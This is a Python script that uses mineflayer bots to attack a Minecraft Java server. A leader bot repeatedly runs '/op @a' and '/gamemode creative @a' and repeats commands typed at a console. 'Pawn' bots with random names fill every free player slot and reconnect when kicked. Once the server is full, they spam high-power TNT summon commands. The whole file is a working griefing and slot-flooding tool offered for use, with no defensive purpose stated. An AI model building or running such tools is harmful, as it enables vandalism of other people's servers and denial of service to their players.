from javascript import require, Once, On
import threading
import random
import time
from mcstatus import JavaServer

HOST = 'YOUR SERVER IP'
PORT = YOUR PORT #default minecraft java server port is 25565

BOT_CONNECT_DELAY = 10
MAX_CONCURRENT_BOTS = 1  # Simultaneous pawns

mineflayer = require('mineflayer')

# Global variables
connected_bots = []
bayonetta_command = None
command_lock = threading.Lock()
console_started = False
command_thread_started = False


def random_nick():
    return f"Bayonetta{random.randint(100000, 999999)}"


def start_tnt_spam(bot):
    """Spam TNT if the server is full"""
    def spam_loop():
        while True:
            try:
                server = JavaServer(HOST, PORT)
                status = server.status()
                if status.players.online >= status.players.max:
                    bot.chat("/summon tnt ~ ~1 ~ {Fuse:80,ExplosionPower:10,Motion:[1,1,0]}")
                    bot.chat("/summon tnt ~ ~1 ~ {Fuse:80,ExplosionPower:10,Motion:[-1,1,0]}")
                    bot.chat("/summon tnt ~ ~1 ~ {Fuse:80,ExplosionPower:10,Motion:[0,1,1]}")
                    bot.chat("/summon tnt ~ ~1 ~ {Fuse:80,ExplosionPower:10,Motion:[0,1,-1]}")
                    # ---
                    bot.chat("/summon tnt ~ ~1 ~ {Fuse:80,ExplosionPower:10,Motion:[1,1,1]}")
                    bot.chat("/summon tnt ~ ~1 ~ {Fuse:80,ExplosionPower:10,Motion:[1,1,-1]}")
                    bot.chat("/summon tnt ~ ~1 ~ {Fuse:80,ExplosionPower:10,Motion:[-1,1,1]}")
                    bot.chat("/summon tnt ~ ~1 ~ {Fuse:80,ExplosionPower:10,Motion:[-1,1,-1]}")
                    # ---
                    bot.chat("/summon tnt ~ ~ ~")
            except Exception:
                time.sleep(1)
            time.sleep(2)
    threading.Thread(target=spam_loop, daemon=True).start()


def create_pawn_bot():
    """Create a pawn bot"""
    username = random_nick()
    try:
        bot = mineflayer.createBot({'host': HOST, 'port': PORT, 'username': username})
        connected_bots.append(bot)
    except Exception as e:
        print(f"[Pawns] Failed to create bot {username}: {e}")
        return

    @Once(bot, 'spawn')
    def on_spawn(*args):
        print(f"[Pawn] {username} has spawned!")
        start_tnt_spam(bot)

    @On(bot, 'error')
    @On(bot, 'kicked')
    @On(bot, 'end')
    def respawn(*args):
        print(f"[Pawn] {username} lost connection. Respawning in 3 sec...")
        time.sleep(3)
        create_pawn_bot()


def spawn_pawns(free_slots):
    """Mass spawn pawns"""
    to_spawn = min(free_slots, MAX_CONCURRENT_BOTS)
    for _ in range(to_spawn):
        threading.Thread(target=create_pawn_bot, daemon=True).start()
        time.sleep(BOT_CONNECT_DELAY)


def main_leader_bot():
    global bayonetta_command, console_started, command_thread_started

    bot = None

    def start_bayonetta():
        nonlocal bot
        try:
            bot = mineflayer.createBot({'host': HOST, 'port': PORT, 'username': "Bayonetta"})
            connected_bots.append(bot)
        except Exception as e:
            print(f"[Leader] Failed to connect to server: {e}")
            bot = None
            return

        @Once(bot, 'spawn')
        def on_spawn(*args):
            global console_started, command_thread_started
            print("[Leader] Bayonetta has spawned!")

            # OP and Creative mode
            def op_creative_loop():
                while True:
                    try:
                        bot.chat("/op @a")
                        bot.chat("/gamemode creative @a")
                    except Exception:
                        time.sleep(1)
                    time.sleep(5)
            threading.Thread(target=op_creative_loop, daemon=True).start()

            # Repeat command every second
            if not command_thread_started:
                command_thread_started = True

                def repeat_command_loop():
                    global bayonetta_command
                    while True:
                        with command_lock:
                            cmd = bayonetta_command
                        if cmd:
                            try:
                                bot.chat(cmd)
                            except Exception:
                                time.sleep(1)
                        time.sleep(1)
                threading.Thread(target=repeat_command_loop, daemon=True).start()

            # Console input (only once)
            if not console_started:
                console_started = True

                def console_loop():
                    global bayonetta_command
                    while True:
                        try:
                            cmd = input("[Command for Bayonetta]: ")
                            if cmd.strip():
                                with command_lock:
                                    bayonetta_command = cmd.strip()
                                print(f"[Leader] New command set: {bayonetta_command}")
                        except Exception:
                            time.sleep(1)
                threading.Thread(target=console_loop, daemon=True).start()

        @On(bot, 'error')
        @On(bot, 'kicked')
        @On(bot, 'end')
        def handle_disconnect(*args):
            print("[Leader] Connection lost, bot will wait for server...")
            bot = None

    # Main server check loop
    while True:
        try:
            server = JavaServer(HOST, PORT)
            status = server.status()
            if bot is None:
                print("[Leader] Server is online! Trying to connect...")
                start_bayonetta()
        except Exception:
            # Server is offline
            if bot is not None:
                print("[Leader] Server unavailable, bot will wait...")
                bot = None
        time.sleep(1)


# --- Start ---
choice = input("Press Enter for the leader bot, or 'f' for mass bots: ").lower()

if choice == "":
    main_leader_bot()
else:
    threading.Thread(target=main_leader_bot, daemon=True).start()
    time.sleep(2)

    while True:
        try:
            server = JavaServer(HOST, PORT)
            status = server.status()
            online = status.players.online
            max_players = status.players.max
            free_slots = max_players - online
            print(f"[Pawns] Players online: {online}/{max_players}, free slots: {free_slots}")

            if free_slots > 0:
                spawn_pawns(free_slots)
            else:
                print("[Pawns] No free slots. Waiting...")
        except Exception as e:
            print(f"[Pawns] Failed to get server status: {e}")

        time.sleep(5)

